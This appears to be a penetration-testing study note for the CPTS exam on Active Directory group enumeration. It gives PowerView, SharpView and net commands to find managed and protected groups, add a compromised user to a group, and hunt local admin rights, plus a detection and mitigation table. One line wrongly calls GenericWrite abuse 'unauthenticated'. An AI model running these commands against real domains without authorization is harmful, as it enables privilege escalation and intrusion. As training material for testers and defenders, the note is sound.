---
tags:
  - cpts
  - penetration-testing
  - active-directory
  - powerview
  - sharpview
  - group-enumeration
date: "2026-08-31"
status: complete
difficulty: intermediate
---

# Active Directory Group Enumeration
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ QREF_HUB]]

> **🎯 Objective:** Understand and apply techniques to enumerate Active Directory groups, identify high-value targets, and exploit group membership misconfigurations for privilege escalation.

---

## 📋 Overview

This section covers the identification of security weaknesses in AD group configurations. Instead of targeting individual users, attackers target groups to inherit bulk permissions. Key concepts include:

**Key Concepts:**
- **High-Value Groups:** Built-in (Domain Admins) and custom software groups (Exchange Trusted Subsystem, LAPS Admins).
- **AdminCount:** Attribute (`admincount=1`) marking critical, protected groups.
- **Managed Groups:** Groups with a delegated manager, often granting `GenericWrite` permissions to that manager.
- **Local vs. Domain Groups:** Domain-wide privileges vs. machine-specific administrative access.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Group Reconnaissance
```powershell
# List all domain groups
Get-DomainGroup -Properties Name

# Get detailed membership of a specific group (SharpView)
.\SharpView.exe Get-DomainGroupMember -Identity 'Help Desk'

# Get detailed membership of a specific group (PowerView)
Get-DomainGroupMember -Identity 'Help Desk'
```

### Hunting Protected & Managed Groups
```powershell
# Find all groups with admincount=1 (Protected Groups)
.\SharpView.exe Get-DomainGroup -AdminCount

# Find groups that have a delegated manager
Find-ManagedSecurityGroups | select GroupName, ManagerName
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Indicator / Flag | Impact | Severity |
|---|---|---|---|
| **Protected Group Membership** | `admincount: 1` | High privilege, strict ACLs | High |
| **Managed Group Exploitation** | Manager has `GenericWrite` on group | Ability to add/remove members | Critical |
| **High-Value Custom Groups** | Exchange, LAPS, Backup Operators | Hidden domain-wide permissions | High |
| **Excessive Local Admin Rights** | User in local `Administrators` group on critical servers | Full control over specific hosts | High |

### Misconfiguration Checklist
- [ ] Non-admin users set as managers of high-privilege groups
- [ ] `GenericWrite` or `WriteOwner` permissions granted to low-privilege users on critical groups
- [ ] Service accounts or contractors placed in high-value groups (e.g., `Exchange Trusted Subsystem`)
- [ ] Users with local admin rights on multiple domain-joined machines

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Managed Group Takeover (GenericWrite)
*If you compromise a user who manages a group, you can add yourself to it.*

```powershell
# 1. Identify the manager of a target group
Get-DomainManagedSecurityGroup | ? GroupName -match "Security Operations"

# 2. Get the SID of the manager (e.g., joe.evans)
$sid = ConvertTo-SID joe.evans

# 3. Verify the manager has GenericWrite permissions on the group
Get-DomainObjectAcl -Identity 'Security Operations' | ?{ $_.SecurityIdentifier -eq $sid }

# 4. Exploit: Add your controlled user to the group (PowerView)
Add-DomainGroupMember -Identity 'Security Operations' -Members 'your_compromised_user'

# Alternative Exploit (Native Windows):
net group "Security Operations" your_compromised_user /add /domain
```

### Attack Vector 2: Domain-Wide Local Admin Hunting
*Find every machine where a specific compromised user has local admin rights.*

```powershell
# 1. Get the SID of the target user
$sid = Convert-NameToSid harry.jones

# 2. Loop through all domain computers to check local group membership
$computers = Get-DomainComputer -Properties dnshostname | select -ExpandProperty dnshostname
foreach ($line in $computers) { 
    Get-NetLocalGroupMember -ComputerName $line | ? {$_.SID -eq $sid} 
}

# 💡 Pro Tip: Use the faster meta-function instead of manual looping:
Find-LocalAdminAccess
```

---

## 🧠 Phase 4: Post-Exploitation

### Incident Response Evasion & Reporting
While attackers focus on exploitation, knowing how defenders track group changes helps you cover tracks or write better reports.

```powershell
# Note: PowerView cannot natively pull group addition dates. 
# Use external modules like Get-ADGroupMemberDate for blue team reporting.
Get-ADGroupMemberDate -Group "Help Desk" -DomainController DC01.INLANEFREIGHT.LOCAL | ? { ($_.Username -match 'harry.jones') -And ($_.State -NotMatch 'ABSENT') }
```
*Defenders use this to correlate with Event ID 4728 (Security Group) or 4732 (Local Group) to find the attacker's origin.*

---

## 🗺️ Exam Mental Model

```text
Group Enum -> Identify High-Value/Managed Groups -> Check ACLs (GenericWrite) -> Compromise Manager -> Add Self to Group -> Lateral Movement
```

> [!SUCCESS] Group Enumeration Rule of Thumb
> Always check `Find-ManagedSecurityGroups`. A low-privilege user with `GenericWrite` over a high-privilege group is a direct, unauthenticated path to privilege escalation.

---

## 🛡️ Defensive Perspective

| Attack / Weakness | Detection | Mitigation |
|---|---|---|
| **Managed Group Abuse** | Event ID 4728/4732 (Member added to group) | Regularly audit `managedBy` attributes; restrict `GenericWrite` on critical groups |
| **AdminCount Manipulation** | Unexpected changes to `adminCount` attribute | Monitor AdminSDHolder thread; alert on modifications to protected group ACLs |
| **Local Admin Sprawl** | Event ID 4732 (User added to local group) | Implement LAPS; use Restricted Groups or Group Policy Preferences to enforce local admin membership |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Don't just hunt Domain Admins.** Custom groups (Exchange, LAPS, Backup) often hold the keys to the kingdom.
> 2. **`GenericWrite` on a group = Game Over.** If you control the manager, you control the membership.
> 3. **Local Admin matters.** A user doesn't need to be a Domain Admin to own a critical server if they are a local admin on it.

---

## 🔗 Related Topics

- [[🤝 14_Delegation]]
- [[📜 13_ACL_Abuse]]
- [[📜 Windows Privilege Escalation Checklist]]
- **LAPS (Local Administrator Password Solution)**

---

## 🧪 Practice

- [ ] Run `Get-DomainGroup -AdminCount` and identify all protected groups in the lab.
- [ ] Use `Find-ManagedSecurityGroups` to find a group with a delegated manager.
- [ ] Verify if that manager has `GenericWrite` permissions using `Get-DomainObjectAcl`.
- [ ] Use `Find-LocalAdminAccess` to map out where your current user has local administrative rights.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ QREF_HUB]]  ·  Manual home → [[README]]

